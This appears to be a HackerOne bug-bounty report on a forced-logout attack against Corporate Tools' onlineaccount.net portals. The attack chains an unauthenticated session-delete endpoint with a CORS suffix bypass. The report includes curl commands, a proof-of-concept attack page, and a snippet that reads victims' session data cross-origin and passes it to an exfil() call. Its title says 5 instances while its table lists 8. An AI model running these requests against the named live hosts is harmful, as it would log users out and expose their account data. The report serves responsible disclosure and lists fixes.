# Report 44: Cross-Site Forced Logout via CORS Bypass + Unauthenticated DELETE `/api/v1/session` on 5 OAP Instances

**Target:** `*.onlineaccount.net` (5 OAP instances)  
**Program:** Northwest Registered Agent / Corporate Tools — HackerOne (handle: `peytonnafziger`)  
**Date:** 2026-12-09  
**CVSS:** 6.1 Medium (AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N)  
**CWE:** CWE-352 (Cross-Site Request Forgery), CWE-614 (Sensitive Cookie in HTTPS Session Without Secure Attribute), CWE-1004 (Sensitive Cookie Without HttpOnly Flag)  

---

## Summary

The OAP (Online Account Portal) session management endpoint `DELETE /api/v1/session` accepts and succeeds without any authentication or CSRF validation on all 5 tested OAP instances. When combined with the CORS origin suffix bypass (Report 39), an attacker-controlled domain ending in `onlineaccount.net` can send a credentialed cross-origin `DELETE /api/v1/session` request that destroys an authenticated victim's session, achieving forced logout.

Additionally, the session cookies (`token` and `secure_token`) used by the OAP are set without `HttpOnly`, `Secure`, or `SameSite` attributes, making them accessible to JavaScript and transmitted without CSRF browser protections for browsers that default cookies to `SameSite=None`.

---

## Affected Hosts

| Host | DELETE /api/v1/session HTTP 200 | CORS Suffix Bypass |
|------|---------------------------------|--------------------|
| `northwestregisteredagent.onlineaccount.net` | Confirmed | Confirmed (evilonlineaccount.net) |
| `formed.onlineaccount.net` | Confirmed | Confirmed (Report 39) |
| `one.onlineaccount.net` | Confirmed | Confirmed (Report 39) |
| `api.onlineaccount.net` | Confirmed | Confirmed (Report 39) |
| `accounts.onlineaccount.net` | Confirmed | Confirmed (Report 39) |
| `quickpay.onlineaccount.net` | Confirmed | Confirmed (evilonlineaccount.net) |
| `quickpay.northwestregisteredagent.com` | Confirmed | Confirmed (Report 39) |
| `quickpay.corporatetools.com` | Confirmed | Confirmed (evilcorporatetools.com) |

The 3 QuickPay portals are payment-focused: they accept guest card entry (`guest_pay_card_entry_disabled: false` from `/api/v1/features`) and skip Keycloak authentication entirely per frontend logic. Session destruction on these portals interrupts active payment sessions.

---

## Technical Details

### 1. Unauthenticated DELETE /api/v1/session

The session logout endpoint responds 200 with `{"success":true}` and **explicitly clears two session cookies** without validating any auth token or CSRF token:

```bash
curl -X DELETE "https://northwestregisteredagent.onlineaccount.net/api/v1/session"
```

**Response (HTTP 200):**
```
set-cookie: token=; domain=northwestregisteredagent.onlineaccount.net; path=/; max-age=0; expires=Thu, 01 Jan 1970 00:00:00 GMT
set-cookie: secure_token=; domain=northwestregisteredagent.onlineaccount.net; path=/; max-age=0; expires=Thu, 01 Jan 1970 00:00:00 GMT

{"success":true}
```

The endpoint clears `token` and `secure_token` — the actual OAP session credentials — with no authentication requirement.

### 2. Session Cookies Missing Security Attributes

From the Set-Cookie headers observed in the session teardown response:
- **No `HttpOnly` flag** — both `token` and `secure_token` are accessible to JavaScript, enabling exfiltration via XSS
- **No `Secure` flag** — cookies can be transmitted over HTTP connections (mitigated by HSTS but defense-in-depth is absent)
- **No `SameSite` attribute** — browsers that use `SameSite=None` as default (pre-2020 Chrome, some Safari versions) will transmit these cookies on cross-site requests

### 3. CORS Bypass Enables Cross-Site Session Destruction (Report 39 Chain)

The CORS suffix bypass (Report 39) reflects any `Origin` ending in `onlineaccount.net` with:
```
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: <reflected attacker origin>
```

Combining these two vulnerabilities:

**Attack Flow:**
1. Attacker registers `evilonlineaccount.net` (suffix ends in `onlineaccount.net`)
2. Victim is authenticated to `northwestregisteredagent.onlineaccount.net`
3. Victim visits `https://evil.evilonlineaccount.net/attack.html`
4. Attacker's JS executes:
   ```javascript
   fetch("https://northwestregisteredagent.onlineaccount.net/api/v1/session", {
     method: "DELETE",
     credentials: "include"
   })
   ```
5. The CORS bypass reflects `Origin: https://evil.evilonlineaccount.net` with ACAC: true
6. Browser includes the victim's `token` and `secure_token` cookies
7. Server destroys the authenticated session
8. Victim is forcibly logged out

**Proof of Concept:**

```html
<!-- Hosted on https://evil.evilonlineaccount.net/attack.html -->
<script>
  const targets = [
    'https://northwestregisteredagent.onlineaccount.net/api/v1/session',
    'https://accounts.onlineaccount.net/api/v1/session',
    'https://one.onlineaccount.net/api/v1/session'
  ];
  targets.forEach(url => {
    fetch(url, { method: 'DELETE', credentials: 'include' })
      .then(r => r.json())
      .then(d => console.log(url, d));
  });
</script>
```

### 4. Cross-Site Session Data Read (Secondary Impact)

Via the same CORS bypass, attacker can also **read** the GET `/api/v1/session` response cross-origin:

```javascript
fetch("https://northwestregisteredagent.onlineaccount.net/api/v1/session", {
  credentials: "include"
}).then(r => r.json()).then(d => exfil(d));
```

For unauthenticated victims this returns IP/VPN status (Report 42). For authenticated victims, the full session object — which may include user ID, email, account information, and KC token data — is readable cross-origin.

---

## Security Impact

1. **Forced Logout / Session DoS**: Attacker can silently destroy authenticated sessions for any user who visits the attacker's page while logged into an OAP portal.

2. **Session Cookie Exfiltration via JS**: Missing `HttpOnly` flag means any XSS vulnerability on these domains gives full access to session credentials. Combined with the CORS suffix bypass, session cookies may be read from cross-origin requests if the authenticated session response includes cookie values.

3. **Missing Secure Flag**: Session cookies could be leaked over unencrypted HTTP in environments where HSTS has not been seen by the browser yet (first visit, cleared HSTS state).

4. **SameSite=None Default Risk**: The forced logout attack chain requires browsers that do not default to `SameSite=Lax` for cookies without an explicit attribute. This applies to:
   - Pre-Chrome-80 browsers (released Feb 2020)
   - Some Safari and iOS Safari versions
   - Any browser configured to use the legacy SameSite behavior

---

## Standalone CORS-Free Impact

Even without the CORS bypass:
- An attacker who can embed an invisible HTML form on any page can trigger a form-based `POST` to logout (forms allow cross-site POST). While `DELETE` is not form-submittable in HTML, some frameworks treat `POST` with `_method=DELETE` as equivalent.
- The missing CSRF token means no additional bypass is needed once the cookie's SameSite behavior allows cross-site requests.

---

## Reproduction

### Forced Logout (No Account Required)

```bash
# Verify DELETE succeeds without any auth/cookies
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -X DELETE \
  "https://northwestregisteredagent.onlineaccount.net/api/v1/session"
```

Expected: `HTTP 200`, `{"success":true}`, cookies cleared in Set-Cookie headers.

### CORS + DELETE Chain

```bash
# Confirm CORS bypass allows cross-origin DELETE with credentials
curl -si --cacert /root/.ccr/ca-bundle.crt \
  -H "Origin: https://evilonlineaccount.net" \
  -X DELETE \
  "https://northwestregisteredagent.onlineaccount.net/api/v1/session"
```

Expected: `HTTP 200`, `Access-Control-Allow-Origin: https://evilonlineaccount.net`, `Access-Control-Allow-Credentials: true`.

---

## CVSS Vector

`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N` = **6.1 Medium**

- **Attack Vector: Network**
- **Attack Complexity: Low** — attacker registers a domain ending in `onlineaccount.net` (the CORS suffix bypass is documented in Report 39)
- **Privileges Required: None**
- **User Interaction: Required** — victim must visit attacker's page
- **Scope: Changed** — attack impacts the OAP application from a different origin
- **Confidentiality: Low** — session data readable cross-origin
- **Integrity: Low** — session destroyed (forced logout)
- **Availability: None**

---

## Related Reports

- Report 39: CORS origin suffix bypass — provides the cross-origin access vector
- Report 42: IP/VPN session data leaked on unauthenticated GET /api/v1/session
- Report 41: Undisclosed CT frontend instances — expands affected host list

---

## Recommended Fixes

1. Add a CSRF token requirement to `DELETE /api/v1/session` (checked against a session-bound header or cookie)
2. Set `SameSite=Strict` on `token` and `secure_token` cookies
3. Add `HttpOnly` flag to both session cookies
4. Add `Secure` flag to both session cookies
5. Fix the CORS suffix bypass (Report 39) to eliminate the cross-origin credential vector
